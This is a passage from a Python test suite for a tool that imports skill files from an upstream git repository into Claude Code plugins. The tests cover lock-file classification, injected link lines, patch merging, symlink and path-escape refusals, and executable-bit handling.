"""Checks for plugins that import files from another repository.

`scripts/import_upstream.py` writes `upstream.lock.json`; these tests hold every
commit to it. What only a checkout of the upstream repository can show, such as
an upstream file the lock never mentions, is checked by `check --source`.
"""
import json
import os
import re
import shutil
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parent))
sys.path.insert(0, str(Path(__file__).parents[1]))
import import_upstream  # noqa: E402
import sync_upstream_pr  # noqa: E402
import upstream_lock  # noqa: E402
from test_review_skill_install import broken_links  # noqa: E402

REPO_ROOT = Path(__file__).parents[2]
LOCKED_PLUGINS = sorted(
    path.parent for path in (REPO_ROOT / 'plugins').glob(f'*/{upstream_lock.LOCK_NAME}'))

# pstack names another skill as "the **arena** skill" and a principle skill as
# "the **prove-it-works** principle". test_skill_delegation.py reads neither.
ANCHOR = 'Read [the adapter](../../docs/adapter.md) first.'
# The line sync inserts goes below the first line that has this link.
LINK = '(../../docs/adapter.md)'
LINE = 'Then read [the second adapter](../../docs/second.md).'
# Upstream wording without the link.
UNLINKED = '# Alpha\n\nRead the adapter first.\n\nUse the **beta** skill.\n'


def unknown_skill_names(plugin):
    """Imported skill text that names a skill the plugin neither has nor skipped."""
    lock = upstream_lock.read(plugin)
    known = {path.parent.name for path in plugin.glob('skills/*/SKILL.md')}
    known |= {Path(path).parent.name for path in upstream_lock.skipped_files(plugin)
              if re.fullmatch(r'skills/[^/]+/SKILL\.md', path)}
    known |= set(lock.get('external_skills', []))
    failures = []
    for path in sorted(upstream_lock.imported_files(plugin)):
        if not path.startswith('skills/') or not path.endswith('.md'):
            continue
        text = (plugin / path).read_text(encoding='utf-8')
        for name, kind in import_upstream.NAMED_SKILL.findall(text):
            if import_upstream.named_skill(name, kind, known) not in known:
                failures.append(f'{path}: {name} {kind}')
    return sorted(set(failures))


class LockedPluginTests(unittest.TestCase):
    def test_the_lock_matches_the_plugin_folder(self):
        self.assertTrue(LOCKED_PLUGINS)
        for plugin in LOCKED_PLUGINS:
            with self.subTest(plugin=plugin.name):
                self.assertEqual(import_upstream.check(plugin), [])

    def test_imported_text_names_only_skills_the_plugin_accounts_for(self):
        for plugin in LOCKED_PLUGINS:
            with self.subTest(plugin=plugin.name):
                self.assertEqual(unknown_skill_names(plugin), [])

    def test_upstream_agent_definitions_are_not_registered(self):
        # Claude Code registers every file in a plugin's agents/ folder.
        for plugin in LOCKED_PLUGINS:
            with self.subTest(plugin=plugin.name):
                self.assertFalse((plugin / 'agents').exists())


def git(repo, *args):
    subprocess.run(
        ['git', '-C', str(repo), '-c', 'user.name=t', '-c', 'user.email=t@example.com',
         '-c', 'commit.gpgsign=false', '-c', 'core.autocrlf=false',
         '-c', f'core.excludesFile={os.devnull}', *args],
        check=True, capture_output=True)


class ImportFixture(unittest.TestCase):
    def setUp(self):
        directory = tempfile.TemporaryDirectory()
        self.addCleanup(directory.cleanup)
        root = Path(directory.name)
        self.source = root / 'upstream'
        self.pack = self.source / 'vendor/pack'
        self.write(self.pack / 'skills/alpha/SKILL.md', f'# Alpha\n\n{ANCHOR}\n\nUse the **beta** skill.\n')
        self.write(self.pack / 'skills/beta/SKILL.md', '# Beta\n\nSee the **gone** skill.\n')
        self.write(self.pack / 'skills/beta/run.sh', '#!/bin/sh\n')
        (self.pack / 'skills/beta/run.sh').chmod(0o755)
        self.write(self.pack / 'skills/gone/SKILL.md', '# Gone\n')
        self.write(self.pack / 'agents/helper.md', 'helper\n')
        self.write(self.pack / 'README.md', 'upstream readme\n')
        self.write(self.source / 'elsewhere/SKILL.md', 'outside the pack\n')
        git(self.source, 'init', '-q')
        self.commit('first')

        self.plugin = root / 'plugins/demo'
        self.write(self.plugin / 'README.md', 'ours\n')
        self.write(self.plugin / upstream_lock.LOCK_NAME, json.dumps({
            'commit': '', 'upstream_root': 'vendor/pack', 'skip': ['skills/gone/'],
            'include': ['skills/beta/run.sh'],
            'relocate': {'agents/': 'upstream-agents/', 'README.md': 'UPSTREAM-README.md'},
            'inject': {'anchor': LINK, 'line': LINE},
            'files': [{'path': 'README.md', 'status': 'local'}]}))

    def write(self, path, text):
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(text)

    def commit(self, message):
        git(self.source, 'add', '-A')
        git(self.source, 'commit', '-q', '-m', message)

    def entries(self):
        return {entry.get('path') or entry['upstream']: entry
                for entry in import_upstream.read_lock(self.plugin)['files']}

    def problems(self, source=True):
        return import_upstream.check(self.plugin, self.source if source else None)


class SyncTests(ImportFixture):
    def test_accept_new_stops_when_a_skip_prefix_matches_nothing(self):
        import_upstream.sync(self.plugin, self.source, accept_new=True)
        self.write(self.pack / 'skills/unwanted/SKILL.md', '# Unwanted\n')
        self.commit('second')
        lock = import_upstream.read_lock(self.plugin)
        # A folder written without its trailing slash.
        lock['skip'].append('skills/unwanted')
        import_upstream.write_lock(self.plugin, lock)
        before = (self.plugin / upstream_lock.LOCK_NAME).read_text()
        with self.assertRaisesRegex(SystemExit, 'skip: skills/unwanted matches no upstream file'):
            import_upstream.sync(self.plugin, self.source, accept_new=True)
        self.assertFalse((self.plugin / 'skills/unwanted').exists())
        self.assertEqual((self.plugin / upstream_lock.LOCK_NAME).read_text(), before)
        # Without --accept-new the file stays unclassified, so sync only warns.
        report = import_upstream.sync(self.plugin, self.source)
        self.assertEqual(report['unclassified'], ['vendor/pack/skills/unwanted/SKILL.md'])
        self.assertIn('skip: skills/unwanted matches no upstream file (end folder prefixes with /)',
                      report['warnings'])
        lock = import_upstream.read_lock(self.plugin)
        lock['skip'][-1] = 'skills/unwanted/'
        import_upstream.write_lock(self.plugin, lock)
        import_upstream.sync(self.plugin, self.source, accept_new=True)
        self.assertEqual(self.entries()['vendor/pack/skills/unwanted/SKILL.md']['status'], 'skipped')
        self.assertFalse((self.plugin / 'skills/unwanted').exists())
        self.assertEqual(self.problems(), [])

    def test_retired_skip_survives_syncs_and_still_excludes_returning_files(self):
        import_upstream.sync(self.plugin, self.source, accept_new=True)
        gone = self.pack / 'skills/gone/SKILL.md'
        gone.unlink()
        for name in ('first.md', 'second.md'):
            self.write(self.pack / name, name)
            self.commit(name)
            report = import_upstream.sync(self.plugin, self.source, accept_new=True)
            self.assertEqual((self.plugin / name).read_text(), name)
            self.assertEqual(report['warnings'], [])
        self.write(gone, 'returned')
        self.commit('restore excluded folder')
        import_upstream.sync(self.plugin, self.source, accept_new=True)
        self.assertFalse((self.plugin / 'skills/gone').exists())
        self.assertEqual(self.problems(), [])

    def test_gitlink_only_changes_do_not_trigger_a_release(self):
        import_upstream.sync(self.plugin, self.source, accept_new=True)
        lock = import_upstream.read_lock(self.plugin)
        first = lock['commit']
        path = 'vendor/pack/sub'
        git(self.source, 'update-index', '--add', '--cacheinfo', f'160000,{first},{path}')
        git(self.source, 'commit', '-qm', 'add a gitlink')
        self.assertFalse(import_upstream.upstream_changed(lock, self.source))
        added = import_upstream.checked_out_commit(self.source)
        git(self.source, 'update-index', '--cacheinfo', f'160000,{added},{path}')
        git(self.source, 'commit', '-qm', 'move the gitlink')
        lock['commit'] = added
        self.assertFalse(import_upstream.upstream_changed(lock, self.source))
        git(self.source, 'update-index', '--force-remove', path)
        git(self.source, 'commit', '-qm', 'remove the gitlink')
        self.assertFalse(import_upstream.upstream_changed(lock, self.source))
        self.write(self.source / path, 'now an ordinary file')
        self.commit('replace gitlink with a blob')
        self.assertTrue(import_upstream.upstream_changed(lock, self.source))

    def test_execution_report_omits_a_preserved_file_that_became_a_link(self):
        import_upstream.sync(self.plugin, self.source, accept_new=True)
        script = self.pack / 'skills/beta/run.sh'
        script.unlink()
        script.symlink_to('SKILL.md')
        self.commit('replace executable with symlink')
        report = import_upstream.sync(self.plugin, self.source)
        self.assertEqual(report['changed_to_symlink'], ['skills/beta/run.sh'])
        self.assertEqual(report['updated'], [])
        self.assertEqual(report['runtime_changes'], [])
        self.assertFalse((self.plugin / 'skills/beta/run.sh').is_symlink())

    def test_link_at_a_new_destination_is_not_written_through(self):
        import_upstream.sync(self.plugin, self.source, accept_new=True)
        self.write(self.pack / 'skills/fresh/SKILL.md', '# Fresh\n')
        self.commit('second')
        # A dangling link is no file for `check` to report, so only the
        # destination check stands between it and a write outside the plugin.
        outside = self.plugin.parents[1] / 'outside/escaped.md'
        outside.parent.mkdir()
        (self.plugin / 'skills/fresh').mkdir()
        (self.plugin / 'skills/fresh/SKILL.md').symlink_to(outside)
        lock = (self.plugin / upstream_lock.LOCK_NAME).read_text()
        with self.assertRaisesRegex(
                SystemExit, 'skills/fresh/SKILL.md: exists but the lock does not list it as imported'):
            import_upstream.sync(self.plugin, self.source, accept_new=True)
        self.assertFalse(outside.exists())
        self.assertEqual((self.plugin / upstream_lock.LOCK_NAME).read_text(), lock)

    def test_symlink_stays_unclassified_until_explicitly_skipped(self):
        link = self.pack / 'alias'
        link.symlink_to('README.md')
        self.commit('add symlink')
        upstream = 'vendor/pack/alias'
        report = import_upstream.sync(self.plugin, self.source, accept_new=True)
        self.assertEqual(report['unclassified'], [upstream])
        self.assertIn(f'{upstream}: upstream file is not classified in the lock', self.problems())
        self.assertFalse((self.plugin / 'alias').exists())
        lock = import_upstream.read_lock(self.plugin)
        lock['skip'].append('alias')
        import_upstream.write_lock(self.plugin, lock)
        import_upstream.sync(self.plugin, self.source)
        self.assertEqual(self.entries()[upstream]['status'], 'skipped')
        self.assertEqual(self.problems(), [])

    def test_existing_import_becoming_symlink_preserves_previous_import(self):
        import_upstream.sync(self.plugin, self.source, accept_new=True)
        target = self.pack / 'README.md'
        target.unlink()
        target.symlink_to('skills/beta/SKILL.md')
        self.commit('change imported file into symlink')
        report = import_upstream.sync(self.plugin, self.source)
        self.assertEqual(report['changed_to_symlink'], ['README.md'])
        self.assertIn('vendor/pack/README.md: a symbolic link must be skipped', self.problems())
        self.assertEqual((self.plugin / 'UPSTREAM-README.md').read_text(), 'upstream readme\n')

    def test_first_import_places_files_and_records_them(self):
        report = import_upstream.sync(self.plugin, self.source, accept_new=True)
        self.assertEqual(len(report['new']), 6)
        entries = self.entries()
        self.assertEqual(
            {path: entry['status'] for path, entry in entries.items()},
            {'README.md': 'local', 'UPSTREAM-README.md': 'verbatim',
             'upstream-agents/helper.md': 'verbatim', 'skills/alpha/SKILL.md': 'injected',
             'skills/beta/SKILL.md': 'verbatim', 'skills/beta/run.sh': 'verbatim',
             'vendor/pack/skills/gone/SKILL.md': 'skipped'})
        self.assertEqual((self.plugin / 'README.md').read_text(), 'ours\n')
        self.assertFalse((self.plugin / 'skills/gone').exists())
        self.assertFalse((self.plugin / 'agents').exists())
        self.assertEqual(
            (self.plugin / 'skills/alpha/SKILL.md').read_text(),
            f'# Alpha\n\n{ANCHOR}\n\n{LINE}\n\nUse the **beta** skill.\n')
        self.assertTrue((self.plugin / 'skills/beta/run.sh').stat().st_mode & 0o100)
        self.assertTrue(entries['skills/beta/run.sh']['executable'])
        self.assertNotIn('executable', entries['skills/beta/SKILL.md'])
        self.assertFalse((self.plugin / 'skills/beta/SKILL.md').stat().st_mode & 0o100)
        alpha = entries['skills/alpha/SKILL.md']
        self.assertNotEqual(alpha['upstream_blob'], alpha['applied_blob'])
        self.assertEqual(self.problems(), [])
        self.assertEqual(upstream_lock.skipped_files(self.plugin), {'skills/gone/SKILL.md'})
        self.assertEqual(upstream_lock.imported_skills(self.plugin), {'alpha', 'beta'})

    def test_running_again_changes_nothing(self):
        import_upstream.sync(self.plugin, self.source, accept_new=True)
        before = (self.plugin / upstream_lock.LOCK_NAME).read_text()
        report = import_upstream.sync(self.plugin, self.source)
        self.assertFalse(any(report.values()))
        self.assertEqual((self.plugin / upstream_lock.LOCK_NAME).read_text(), before)

    def test_upstream_change_is_followed_and_the_line_inserted_again(self):
        import_upstream.sync(self.plugin, self.source, accept_new=True)
        self.write(self.pack / 'skills/alpha/SKILL.md', f'# Alpha 2\n\n{ANCHOR}\n')
        # Upstream moves its anchor from one skill to another.
        self.write(self.pack / 'skills/beta/SKILL.md', f'# Beta\n\n{ANCHOR}\n')
        self.write(self.pack / 'skills/gone/extra.md', 'still skipped\n')
        self.commit('second')
        report = import_upstream.sync(self.plugin, self.source)
        self.assertEqual(report['updated'], [
            'vendor/pack/skills/alpha/SKILL.md', 'vendor/pack/skills/beta/SKILL.md'])
        self.assertEqual(report['new'], ['vendor/pack/skills/gone/extra.md'])
        self.assertEqual(
            (self.plugin / 'skills/alpha/SKILL.md').read_text(),
            f'# Alpha 2\n\n{ANCHOR}\n\n{LINE}\n')
        self.assertEqual(self.entries()['skills/beta/SKILL.md']['status'], 'injected')
        self.assertEqual(self.problems(), [])

    def test_reworded_anchor_line_keeps_the_generated_line(self):
        import_upstream.sync(self.plugin, self.source, accept_new=True)
        reworded = ANCHOR.replace(' first.', ', first.')
        self.write(self.pack / 'skills/alpha/SKILL.md',
                   f'# Alpha\n\n{reworded}\n\nUse the **beta** skill.\n')
        self.commit('second')
        import_upstream.sync(self.plugin, self.source)
        self.assertEqual(self.entries()['skills/alpha/SKILL.md']['status'], 'injected')
        self.assertEqual(
            (self.plugin / 'skills/alpha/SKILL.md').read_text(),
            f'# Alpha\n\n{reworded}\n\n{LINE}\n\nUse the **beta** skill.\n')
        self.assertEqual(self.problems(), [])

    def test_crlf_upstream_gets_the_generated_line_with_crlf(self):
        self.write(self.pack / 'skills/alpha/SKILL.md',
                   f'# Alpha\r\n\r\n  {ANCHOR}  \r\n\r\nUse the **beta** skill.\r\n')
        self.commit('second')
        import_upstream.sync(self.plugin, self.source, accept_new=True)
        self.assertEqual(self.entries()['skills/alpha/SKILL.md']['status'], 'injected')
        self.assertEqual(
            (self.plugin / 'skills/alpha/SKILL.md').read_bytes(),
            f'# Alpha\r\n\r\n  {ANCHOR}  \r\n\r\n{LINE}\r\n\r\nUse the **beta** skill.\r\n'.encode())
        self.assertEqual(self.problems(), [])

    def test_text_right_below_the_anchor_is_kept_apart_from_the_generated_line(self):
        self.write(self.pack / 'skills/alpha/SKILL.md', f'# Alpha\n\n{ANCHOR}\nUse the **beta** skill.\n')
        self.commit('second')
        import_upstream.sync(self.plugin, self.source, accept_new=True)
        self.assertEqual(
            (self.plugin / 'skills/alpha/SKILL.md').read_text(),
            f'# Alpha\n\n{ANCHOR}\n\n{LINE}\n\nUse the **beta** skill.\n')
        self.assertEqual(self.problems(), [])

    def test_anchor_ending_the_file_takes_the_file_line_ending_and_no_final_break(self):
        for text, expected in (
                (f'# Alpha\r\n\r\n{ANCHOR}', f'# Alpha\r\n\r\n{ANCHOR}\r\n\r\n{LINE}'),
                (f'# Alpha\n\n{ANCHOR}', f'# Alpha\n\n{ANCHOR}\n\n{LINE}')):
            with self.subTest(text=text):
                self.write(self.pack / 'skills/alpha/SKILL.md', text)
                self.commit(f'end with {text!r}')
                import_upstream.sync(self.plugin, self.source, accept_new=True)
                self.assertEqual(
                    (self.plugin / 'skills/alpha/SKILL.md').read_bytes(), expected.encode())
                self.assertEqual(self.problems(), [])

    def test_injected_file_losing_the_anchor_upstream_stops_before_writing(self):
        import_upstream.sync(self.plugin, self.source, accept_new=True)
        target = self.plugin / 'skills/alpha/SKILL.md'
        before = target.read_text()
        lock = (self.plugin / upstream_lock.LOCK_NAME).read_text()
        self.write(self.pack / 'skills/alpha/SKILL.md', UNLINKED)
        self.write(self.pack / 'README.md', 'changed too\n')
        self.commit('second')
        with self.assertRaises(SystemExit) as stopped:
            import_upstream.sync(self.plugin, self.source)
        self.assertIn(f'skills/alpha/SKILL.md: upstream no longer has a line with {LINK}, '
                      'so the generated line would be lost', str(stopped.exception))
        self.assertEqual(target.read_text(), before)
        self.assertEqual((self.plugin / 'UPSTREAM-README.md').read_text(), 'upstream readme\n')
        self.assertEqual((self.plugin / upstream_lock.LOCK_NAME).read_text(), lock)
        # A verbatim entry must be paired with the original bytes.
        changed = import_upstream.read_lock(self.plugin)
        for entry in changed['files']:
            if entry.get('path') == 'skills/alpha/SKILL.md':
                entry['status'] = 'verbatim'
                del entry['applied_blob']
                target.write_bytes(import_upstream.git_output(
                    self.source, 'cat-file', 'blob', entry['upstream_blob']))
        import_upstream.write_lock(self.plugin, changed)
        import_upstream.sync(self.plugin, self.source)
        self.assertEqual(target.read_text(), UNLINKED)
        self.assertEqual(self.problems(), [])

    def test_merge_that_drops_the_generated_line_from_a_patched_file_stops_before_writing(self):
        import_upstream.sync(self.plugin, self.source, accept_new=True)
        target = self.plugin / 'skills/alpha/SKILL.md'
        target.write_text(target.read_text().replace('**beta** skill', '**beta** skill here'))
        import_upstream.mark_patched(self.plugin, 'skills/alpha/SKILL.md')
        before = target.read_text()
        lock = (self.plugin / upstream_lock.LOCK_NAME).read_text()
        self.write(self.pack / 'skills/alpha/SKILL.md', UNLINKED)
        self.commit('second')
        with self.assertRaises(SystemExit) as stopped:
            import_upstream.sync(self.plugin, self.source)
        self.assertIn(f'skills/alpha/SKILL.md: upstream no longer has a line with {LINK}, '
                      'so the merge would drop the generated line', str(stopped.exception))
        self.assertEqual(target.read_text(), before)
        self.assertEqual((self.plugin / upstream_lock.LOCK_NAME).read_text(), lock)

    def test_unusable_inject_rule_stops_before_writing(self):
        lock = import_upstream.read_lock(self.plugin)
        for rule in ({'anchor': ' ', 'line': LINE}, {'after': ANCHOR, 'line': LINE}):
            lock['inject'] = rule
            import_upstream.write_lock(self.plugin, lock)
            with self.subTest(rule=rule), self.assertRaises(SystemExit) as stopped:
                import_upstream.sync(self.plugin, self.source, accept_new=True)
            self.assertIn('inject: needs a non-empty anchor and line', str(stopped.exception))
            self.assertFalse((self.plugin / 'skills').exists())

    def test_new_upstream_file_waits_for_a_person(self):
        import_upstream.sync(self.plugin, self.source, accept_new=True)
        self.write(self.pack / 'skills/fresh/SKILL.md', '# Fresh\n')
        self.commit('second')
        report = import_upstream.sync(self.plugin, self.source)
        self.assertEqual(report['unclassified'], ['vendor/pack/skills/fresh/SKILL.md'])
        self.assertFalse((self.plugin / 'skills/fresh').exists())
        self.assertEqual(self.problems(source=False), [])
        self.assertEqual(self.problems(), [
            'vendor/pack/skills/fresh/SKILL.md: upstream file is not classified in the lock'])

    def test_file_deleted_upstream_is_reported_and_kept(self):
        import_upstream.sync(self.plugin, self.source, accept_new=True)
        (self.pack / 'agents/helper.md').unlink()
        self.commit('second')
        report = import_upstream.sync(self.plugin, self.source)
        self.assertEqual(report['removed'], ['vendor/pack/agents/helper.md'])
        self.assertTrue((self.plugin / 'upstream-agents/helper.md').is_file())
        self.assertEqual(self.problems(), [
            'vendor/pack/agents/helper.md: listed but absent upstream; delete it or mark it local'])

    def test_uncommitted_upstream_edits_are_not_imported(self):
        (self.pack / 'skills/beta/SKILL.md').write_text('not committed\n')
        (self.pack / 'skills/beta/run.sh').chmod(0o644)
        self.write(self.pack / 'skills/untracked/SKILL.md', 'not tracked\n')
        import_upstream.sync(self.plugin, self.source, accept_new=True)
        self.assertEqual(
            (self.plugin / 'skills/beta/SKILL.md').read_text(), '# Beta\n\nSee the **gone** skill.\n')
        self.assertTrue(import_upstream.is_executable(self.plugin / 'skills/beta/run.sh'))
        self.assertFalse((self.plugin / 'skills/untracked').exists())
        self.assertEqual(self.problems(), [])

    def test_upstream_file_that_would_replace_a_local_file_stops_before_writing(self):
        import_upstream.sync(self.plugin, self.source, accept_new=True)
        before = (self.plugin / upstream_lock.LOCK_NAME).read_text()
        self.write(self.pack / 'skills/alpha/SKILL.md', '# Alpha, changed\n')
        # README.md is relocated, so only a new upstream file can land on ours.
        self.write(self.plugin / 'CHANGELOG.md', 'our history\n')
        lock = import_upstream.read_lock(self.plugin)
        lock['files'].append({'path': 'CHANGELOG.md', 'status': 'local'})
        import_upstream.write_lock(self.plugin, lock)
        before = (self.plugin / upstream_lock.LOCK_NAME).read_text()
        self.write(self.pack / 'CHANGELOG.md', 'their history\n')
        self.commit('second')
        with self.assertRaises(SystemExit) as stopped:
            import_upstream.sync(self.plugin, self.source, accept_new=True)
        self.assertIn('CHANGELOG.md: is a file written in this repository', str(stopped.exception))
        self.assertEqual((self.plugin / 'CHANGELOG.md').read_text(), 'our history\n')
        self.assertIn(LINE, (self.plugin / 'skills/alpha/SKILL.md').read_text())
        self.assertEqual((self.plugin / upstream_lock.LOCK_NAME).read_text(), before)

    def test_colliding_or_escaping_destinations_stop_before_writing(self):
        lock = import_upstream.read_lock(self.plugin)
        lock['relocate']['agents/'] = 'skills/beta/'
        import_upstream.write_lock(self.plugin, lock)
        self.write(self.pack / 'agents/run.sh', 'collides\n')
        self.write(self.plugin / 'skills/alpha/SKILL.md', 'written here, never listed\n')
        self.commit('second')
        with self.assertRaises(SystemExit) as stopped:
            import_upstream.sync(self.plugin, self.source, accept_new=True)
        self.assertIn('skills/alpha/SKILL.md: not listed', str(stopped.exception))
        (self.plugin / 'skills/alpha/SKILL.md').unlink()
        with self.assertRaises(SystemExit) as stopped:
            import_upstream.sync(self.plugin, self.source, accept_new=True)
        self.assertIn('skills/beta/run.sh: two upstream files are placed here', str(stopped.exception))
        self.assertFalse((self.plugin / 'skills/beta').exists())

        lock['relocate']['agents/'] = '../outside/'
        import_upstream.write_lock(self.plugin, lock)
        with self.assertRaises(SystemExit) as stopped:
            import_upstream.sync(self.plugin, self.source, accept_new=True)
        self.assertIn('../outside/helper.md: leaves the plugin folder', str(stopped.exception))
        self.assertFalse((self.plugin.parent / 'outside').exists())

    def test_upstream_file_turned_folder_stops_before_writing(self):
        self.write(self.pack / 'skills/beta/templates', 'one file\n')
        self.commit('second')
        import_upstream.sync(self.plugin, self.source, accept_new=True)
        before = (self.plugin / upstream_lock.LOCK_NAME).read_text()
        (self.pack / 'skills/beta/templates').unlink()
        self.write(self.pack / 'skills/beta/templates/default.md', 'now a folder\n')
        self.write(self.pack / 'skills/alpha/SKILL.md', '# Alpha, changed\n')
        self.commit('third')
        with self.assertRaises(SystemExit) as stopped:
            import_upstream.sync(self.plugin, self.source, accept_new=True)
        self.assertIn('skills/beta/templates is a file here; remove it first',
                      str(stopped.exception))
        self.assertIn(LINE, (self.plugin / 'skills/alpha/SKILL.md').read_text())
        self.assertEqual((self.plugin / upstream_lock.LOCK_NAME).read_text(), before)

    def test_lock_names_the_commit_the_files_were_read_from(self):
        first = import_upstream.checked_out_commit(self.source)
        listing = import_upstream.upstream_files

        def moving(source, commit, root):
            files = listing(source, commit, root)
            self.write(self.pack / 'skills/beta/SKILL.md', '# Beta, later\n')
            self.commit('lands while sync runs')
            return files

        import_upstream.upstream_files = moving
        self.addCleanup(setattr, import_upstream, 'upstream_files', listing)
        import_upstream.sync(self.plugin, self.source, accept_new=True)
        import_upstream.upstream_files = listing
        self.assertEqual(import_upstream.read_lock(self.plugin)['commit'], first)
        self.assertIn('**gone**', (self.plugin / 'skills/beta/SKILL.md').read_text())
        git(self.source, 'checkout', '-q', first)
        self.assertEqual(self.problems(), [])

    def test_skipped_file_deleted_upstream_leaves_the_lock(self):
        import_upstream.sync(self.plugin, self.source, accept_new=True)
        (self.pack / 'skills/gone/SKILL.md').unlink()
        self.commit('second')
        report = import_upstream.sync(self.plugin, self.source)
        self.assertEqual(report['removed'], [])
        self.assertNotIn('vendor/pack/skills/gone/SKILL.md', self.entries())
        self.assertEqual(self.problems(), [])

    def patch_beta(self):
        import_upstream.sync(self.plugin, self.source, accept_new=True)
        target = self.plugin / 'skills/beta/SKILL.md'
        target.write_text('# Beta\n\nSee the **gone** skill.\n\nOur added step.\n')
        import_upstream.mark_patched(self.plugin, 'skills/beta/SKILL.md')
        self.assertEqual(self.problems(), [])
        return target

    def test_upstream_change_is_merged_into_a_patched_file(self):
        target = self.patch_beta()
        self.write(self.pack / 'skills/beta/SKILL.md', '# Beta, renamed\n\nSee the **gone** skill.\n')
        self.commit('second')
        report = import_upstream.sync(self.plugin, self.source)
        self.assertEqual(report['patched'], ['skills/beta/SKILL.md'])
        self.assertEqual(report['conflicts'], [])
        self.assertEqual(
            target.read_text(), '# Beta, renamed\n\nSee the **gone** skill.\n\nOur added step.\n')
        self.assertEqual(self.entries()['skills/beta/SKILL.md']['status'], 'patched')
        self.assertEqual(self.problems(), [])

    def test_untouched_patched_file_is_left_alone(self):
        target = self.patch_beta()
        before = target.read_bytes()
        self.write(self.pack / 'README.md', 'changed elsewhere\n')
        self.commit('second')
        report = import_upstream.sync(self.plugin, self.source)
        self.assertEqual(report['patched'], ['skills/beta/SKILL.md'])
        self.assertEqual(target.read_bytes(), before)
        self.assertEqual(self.problems(), [])

    def test_new_upstream_file_cannot_take_the_place_of_a_kept_patched_file(self):
        import_upstream.sync(self.plugin, self.source, accept_new=True)
        target = self.plugin / 'upstream-agents/helper.md'
        target.write_text('helper, patched\n')
        import_upstream.mark_patched(self.plugin, 'upstream-agents/helper.md')
        before = (self.plugin / upstream_lock.LOCK_NAME).read_text()
        self.write(self.pack / 'upstream-agents/helper.md', 'another helper\n')
        self.commit('second')
        with self.assertRaises(SystemExit) as stopped:
            import_upstream.sync(self.plugin, self.source, accept_new=True)
        self.assertIn('upstream-agents/helper.md: already holds the upstream file '
                      'vendor/pack/agents/helper.md', str(stopped.exception))
        self.assertEqual(target.read_text(), 'helper, patched\n')
        self.assertEqual((self.plugin / upstream_lock.LOCK_NAME).read_text(), before)

    def test_unrecorded_edit_to_a_patched_file_is_not_merged_into_the_patch(self):
        target = self.patch_beta()
        target.write_text(target.read_text() + '\nA draft nobody recorded.\n')
        before = (self.plugin / upstream_lock.LOCK_NAME).read_text()
        # Upstream changing another file only must stop too, then the patched one.
        for changed in ('README.md', 'skills/beta/SKILL.md'):
            self.write(self.pack / changed, '# Beta, renamed\n\nSee the **gone** skill.\n')
            self.commit(f'change {changed}')
            with self.subTest(changed=changed), self.assertRaises(SystemExit) as stopped:
                import_upstream.sync(self.plugin, self.source)
            self.assertIn('skills/beta/SKILL.md: differs from the recorded patch',
                          str(stopped.exception))
            self.assertIn('A draft nobody recorded.', target.read_text())
            self.assertEqual((self.plugin / 'UPSTREAM-README.md').read_text(), 'upstream readme\n')
            self.assertEqual((self.plugin / upstream_lock.LOCK_NAME).read_text(), before)

    def test_unrecorded_edit_to_a_patched_file_deleted_upstream_stops_too(self):
        target = self.patch_beta()
        target.write_text(target.read_text() + '\nA draft nobody recorded.\n')
        before = (self.plugin / upstream_lock.LOCK_NAME).read_text()
        (self.pack / 'skills/beta/SKILL.md').unlink()
        self.write(self.pack / 'README.md', 'changed too\n')
        self.commit('second')
        with self.assertRaises(SystemExit) as stopped:
            import_upstream.sync(self.plugin, self.source)
        self.assertIn('skills/beta/SKILL.md: differs from the recorded patch', str(stopped.exception))
        self.assertEqual((self.plugin / 'UPSTREAM-README.md').read_text(), 'upstream readme\n')
        self.assertEqual((self.plugin / upstream_lock.LOCK_NAME).read_text(), before)

    def test_skip_written_from_the_repository_root_is_refused(self):
        import_upstream.sync(self.plugin, self.source, accept_new=True)
        self.write(self.pack / 'skills/fresh/SKILL.md', '# Fresh\n')
        self.commit('second')
        lock = import_upstream.read_lock(self.plugin)
        lock['skip'].append('vendor/pack/skills/fresh/')
        import_upstream.write_lock(self.plugin, lock)
        with self.assertRaises(SystemExit) as stopped:
            import_upstream.sync(self.plugin, self.source, accept_new=True)
        self.assertIn('skip: vendor/pack/skills/fresh/ starts with upstream_root',
                      str(stopped.exception))
        self.assertFalse((self.plugin / 'skills/fresh').exists())
        self.assertEqual(self.problems(source=False), [
            'skip: vendor/pack/skills/fresh/ starts with upstream_root; '
            'write it relative to vendor/pack/'])

    def test_executable_bit_change_alone_reaches_a_patched_file(self):
        import_upstream.sync(self.plugin, self.source, accept_new=True)
        target = self.plugin / 'skills/beta/run.sh'
        target.write_text('#!/bin/sh\necho ours\n')
        import_upstream.mark_patched(self.plugin, 'skills/beta/run.sh')
        (self.pack / 'skills/beta/run.sh').chmod(0o644)
        self.commit('second')
        import_upstream.sync(self.plugin, self.source)
        self.assertEqual(target.read_text(), '#!/bin/sh\necho ours\n')
        self.assertFalse(import_upstream.is_executable(target))
        self.assertNotIn('executable', self.entries()['skills/beta/run.sh'])
        self.assertEqual(self.problems(), [])

    def test_conflicting_upstream_change_leaves_markers_that_fail_the_check(self):
        target = self.patch_beta()
        self.write(self.pack / 'skills/beta/SKILL.md',
                   '# Beta\n\nSee the **gone** skill.\n\nTheir added step.\n')
        self.commit('second')
        report = import_upstream.sync(self.plugin, self.source)
        self.assertEqual(report['conflicts'], ['skills/beta/SKILL.md'])
        self.assertIn('<<<<<<< this repository', target.read_text())
        self.assertEqual(self.problems(), ['skills/beta/SKILL.md: has a merge conflict marker'])
        target.write_text('# Beta\n\nSee the **gone** skill.\n\nBoth steps.\n')
        self.assertEqual(self.problems(), [
            'skills/beta/SKILL.md: content does not match applied_blob'])
        import_upstream.mark_patched(self.plugin, 'skills/beta/SKILL.md')
        self.assertEqual(self.problems(), [])

    def test_patch_on_an_injected_file_keeps_the_generated_line(self):
        import_upstream.sync(self.plugin, self.source, accept_new=True)
        target = self.plugin / 'skills/alpha/SKILL.md'
        target.write_text(target.read_text().replace('**beta** skill', '**beta** skill here'))
        import_upstream.mark_patched(self.plugin, 'skills/alpha/SKILL.md')
        self.write(self.pack / 'skills/alpha/SKILL.md',
                   f'# Alpha 2\n\n{ANCHOR}\n\nUse the **beta** skill.\n')
        self.commit('second')
        report = import_upstream.sync(self.plugin, self.source)
        self.assertEqual(report['conflicts'], [])
        self.assertEqual(
            target.read_text(),
            f'# Alpha 2\n\n{ANCHOR}\n\n{LINE}\n\nUse the **beta** skill here.\n')

    def test_only_an_imported_file_can_be_marked_patched(self):
        import_upstream.sync(self.plugin, self.source, accept_new=True)
        for path in ('README.md', 'skills/gone/SKILL.md', 'nowhere.md'):
            with self.subTest(path=path), self.assertRaises(SystemExit):
